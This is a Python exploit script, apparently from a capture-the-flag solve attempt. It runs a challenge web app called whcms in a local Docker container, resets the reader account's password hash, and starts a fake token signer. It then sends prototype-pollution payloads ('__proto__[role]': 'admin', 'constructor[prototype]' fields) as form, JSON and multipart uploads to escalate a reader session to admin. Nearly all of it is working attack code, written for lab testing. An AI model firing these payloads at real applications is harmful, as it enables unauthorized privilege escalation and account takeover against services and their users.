#!/usr/bin/env python3
import http.client
import http.server
import json
import os
from pathlib import Path
import shutil
import socketserver
import sqlite3
import subprocess
import threading
import time
from urllib.parse import urlencode


ATT = Path(__file__).resolve().parent
CHAL = ATT.parents[1]
OUT = ATT / "body_prototype_pollution_probe"
RUNTIME = OUT / "runtime"
IMAGE = "whcms-codex03-init:latest"
NAME = "whcms-codex05-proto-body"
WEB_PORT = 18098
SIGNER_PORT = 19108
KNOWN_READER_HASH = "c060a96bb165008e8cc72c309ab4359e3f3e2951d460250fe1c4e34c74bf998f"
PNG = bytes.fromhex("89504e470d0a1a0a0000000d4948445200000001000000010802000000907753de0000000c4944415408d763f8ffff3f0005fe02fea73581e70000000049454e44ae426082")


class ThreadingHTTPServer(socketserver.ThreadingMixIn, http.server.HTTPServer):
    daemon_threads = True
    allow_reuse_address = True


def reset_runtime():
    if OUT.exists():
        shutil.rmtree(OUT)
    for sub in ["data", "config", "logs", "uploads", "run"]:
        (RUNTIME / sub).mkdir(parents=True, exist_ok=True)
    src = CHAL / "solve" / "attempt-codex-03" / "docker_runtime_samples" / "run-0"
    for rel in [
        "data/whcms.sqlite",
        "data/admin-note.txt",
        "config/uov_meta.json",
        "config/uov_public.bin",
        "logs/uov-selftest.log",
        "run/uov_private.json",
        "run/signer_secret",
    ]:
        shutil.copy2(src / rel, RUNTIME / rel)
    db = sqlite3.connect(RUNTIME / "data" / "whcms.sqlite")
    db.execute("update users set password_hash=? where username='reader'", (KNOWN_READER_HASH,))
    db.commit()
    db.close()
    for p in OUT.rglob("*"):
        try:
            os.chmod(p, 0o777 if p.is_dir() else 0o666)
        except OSError:
            pass


def start_fake_signer(log):
    class Handler(http.server.BaseHTTPRequestHandler):
        def do_POST(self):
            n = int(self.headers.get("content-length", "0") or "0")
            body = self.rfile.read(n)
            rec = {"path": self.path, "body_raw": body.decode("utf-8", "replace")}
            try:
                rec["body_json"] = json.loads(body)
            except Exception:
                rec["body_json"] = None
            log.append(rec)
            data = json.dumps({"token": "FAKE.TOKEN"}).encode()
            self.send_response(200)
            self.send_header("content-type", "application/json")
            self.send_header("content-length", str(len(data)))
            self.end_headers()
            self.wfile.write(data)

        def log_message(self, *_args):
            return

    srv = ThreadingHTTPServer(("127.0.0.1", SIGNER_PORT), Handler)
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    return srv


def start_web():
    subprocess.run(["docker", "rm", "-f", NAME], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    sh = "set -euo pipefail; chown -R whcms:whcms /app/data /app/config /app/logs /app/uploads /run/whcms; gosu whcms /app/bin/whcms-web"
    cmd = [
        "docker", "run", "--name", NAME, "--rm", "--platform", "linux/amd64",
        "--add-host", "host.docker.internal:host-gateway",
        "-p", f"127.0.0.1:{WEB_PORT}:3000",
        "-v", f"{RUNTIME / 'data'}:/app/data",
        "-v", f"{RUNTIME / 'config'}:/app/config",
        "-v", f"{RUNTIME / 'logs'}:/app/logs",
        "-v", f"{RUNTIME / 'uploads'}:/app/uploads",
        "-v", f"{RUNTIME / 'run'}:/run/whcms",
        "-e", f"SIGNER_URL=http://host.docker.internal:{SIGNER_PORT}",
        "--entrypoint", "/bin/bash",
        IMAGE,
        "-lc",
        sh,
    ]
    return subprocess.Popen(cmd, stdout=(OUT / "web.stdout").open("wb"), stderr=(OUT / "web.stderr").open("wb"))


def req(method, path, cookie=None, body=None, ctype=None):
    headers = {}
    if cookie:
        headers["Cookie"] = cookie
    if body is not None:
        headers["Content-Length"] = str(len(body))
    if ctype:
        headers["Content-Type"] = ctype
    conn = http.client.HTTPConnection("127.0.0.1", WEB_PORT, timeout=8)
    conn.request(method, path, body=body, headers=headers)
    resp = conn.getresponse()
    data = resp.read()
    out = {"status": resp.status, "headers": {k.lower(): v for k, v in resp.getheaders()}, "body_head": data[:300].decode("utf-8", "replace")}
    conn.close()
    return out


def wait_ready():
    for _ in range(80):
        try:
            if req("GET", "/")["status"] in (200, 302):
                return True
        except Exception:
            pass
        time.sleep(0.25)
    return False


def multipart(fields, files):
    boundary = "----codex05proto"
    chunks = []
    for k, v in fields:
        chunks.append(f"--{boundary}\r\nContent-Disposition: form-data; name=\"{k}\"\r\n\r\n{v}\r\n".encode())
    for field, filename, content, ctype in files:
        chunks.append(f"--{boundary}\r\nContent-Disposition: form-data; name=\"{field}\"; filename=\"{filename}\"\r\nContent-Type: {ctype}\r\n\r\n".encode())
        chunks.append(content + b"\r\n")
    chunks.append(f"--{boundary}--\r\n".encode())
    return b"".join(chunks), f"multipart/form-data; boundary={boundary}"


def dashboard_body(cookie, signer_log):
    before = len(signer_log)
    resp = req("GET", "/dashboard", cookie=cookie)
    return {"response": resp, "new_signer_calls": signer_log[before:]}


def main():
    reset_runtime()
    signer_log = []
    signer = start_fake_signer(signer_log)
    proc = start_web()
    result = {"cases": []}
    try:
        if not wait_ready():
            raise RuntimeError("web not ready")
        login = req("GET", "/login?" + urlencode({"username": "reader", "password": "readerpw"}))
        cookie = login["headers"].get("set-cookie", "").split(";", 1)[0]
        result["login"] = login
        result["baseline"] = dashboard_body(cookie, signer_log)

        cases = []
        form_pollute = urlencode({
            "title": "proto-form",
            "body": "body",
            "public": "1",
            "__proto__[username]": "whale",
            "__proto__[role]": "admin",
            "constructor[prototype][username]": "whale",
            "constructor[prototype][role]": "admin",
        }).encode()
        cases.append(("posts_urlencoded_proto", "POST", "/dashboard/posts", form_pollute, "application/x-www-form-urlencoded"))

        json_pollute = json.dumps({
            "title": "proto-json",
            "body": "body",
            "public": "1",
            "__proto__": {"username": "whale", "role": "admin"},
            "constructor": {"prototype": {"username": "whale", "role": "admin"}},
        }).encode()
        cases.append(("posts_json_proto", "POST", "/dashboard/posts", json_pollute, "application/json"))

        mp_body, mp_type = multipart([
            ("username", "profile"),
            ("__proto__[username]", "whale"),
            ("__proto__[role]", "admin"),
            ("constructor[prototype][username]", "whale"),
            ("constructor[prototype][role]", "admin"),
        ], [("image", "tiny.png", PNG, "image/png")])
        cases.append(("upload_multipart_proto", "POST", "/upload", mp_body, mp_type))

        for label, method, path, body, ctype in cases:
            mutation = req(method, path, cookie=cookie, body=body, ctype=ctype)
            after = dashboard_body(cookie, signer_log)
            # Also test a fresh login after the mutation in case issueSession copies polluted defaults.
            fresh_login = req("GET", "/login?" + urlencode({"username": "reader", "password": "readerpw"}))
            fresh_cookie = fresh_login["headers"].get("set-cookie", "").split(";", 1)[0]
            fresh_dash = dashboard_body(fresh_cookie, signer_log) if fresh_cookie.startswith("sid=") else None
            result["cases"].append({
                "label": label,
                "mutation": mutation,
                "after_dashboard": after,
                "fresh_login": fresh_login,
                "fresh_dashboard": fresh_dash,
            })
    finally:
        subprocess.run(["docker", "rm", "-f", NAME], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        if proc.poll() is None:
            proc.kill()
        signer.shutdown()
    (OUT / "result.json").write_text(json.dumps(result, indent=2) + "\n")
    bodies = []
    for c in result["cases"]:
        for bucket in ["after_dashboard", "fresh_dashboard"]:
            if c.get(bucket):
                bodies.extend(x.get("body_json") for x in c[bucket]["new_signer_calls"])
    summary = {
        "baseline": [x.get("body_json") for x in result["baseline"]["new_signer_calls"]],
        "case_bodies": [
            {
                "label": c["label"],
                "after": [x.get("body_json") for x in c["after_dashboard"]["new_signer_calls"]],
                "fresh": [x.get("body_json") for x in (c.get("fresh_dashboard") or {}).get("new_signer_calls", [])],
            }
            for c in result["cases"]
        ],
        "admin_bodies": [b for b in bodies if isinstance(b, dict) and (b.get("username") == "whale" or b.get("role") == "admin")],
    }
    (OUT / "summary.json").write_text(json.dumps(summary, indent=2) + "\n")
    print(json.dumps(summary, indent=2))


if __name__ == "__main__":
    main()
